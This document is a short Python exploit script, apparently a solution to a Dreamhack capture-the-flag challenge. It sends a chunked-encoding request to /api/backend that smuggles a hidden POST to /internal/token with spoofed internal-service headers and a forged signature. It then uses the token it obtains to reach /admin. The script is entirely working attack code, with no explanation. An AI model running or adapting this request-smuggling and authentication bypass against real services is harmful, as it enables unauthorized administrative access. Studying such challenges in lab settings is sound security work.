import socket
import requests
from datetime import datetime, timezone
import json

HOST = "host3.dreamhack.games"
PORT = 24500

timestamp = datetime.now(timezone.utc).replace(tzinfo=None).isoformat()

content = (
    "0\r\n\r\n"
    "POST /internal/token HTTP/1.1\r\n"
    "X-Internal-Service: service\r\n"
    "X-Internal-Sign: " + "a" * 64 + "\r\n"
    "X-Request-Timestamp: " + timestamp + "\r\n"
    "\r\n"
)

body = (
    f"{len(content.encode()):x}\r\n"
    + content
    + "\r\n0\r\n\r\n"
).encode()

s = socket.create_connection((HOST, PORT))

request = (
    b"POST /api/backend HTTP/1.1\r\n"
    + f"Host: {HOST}\r\n".encode()
    + b"Transfer-Encoding: chunked\r\n"
    + b"Connection: close\r\n"
    + b"\r\n"
    + body
)

s.sendall(request)

response = b""
while True:
    data = s.recv(4096)
    if not data:
        break
    response += data


data = json.loads(response.decode().split('\r\n\r\n')[1])

r = requests.get(
    f"http://{HOST}:{PORT}/admin",
    headers={"Authorization": f"Bearer {data['token']}"}
)

print(r.status_code)
print(r.text)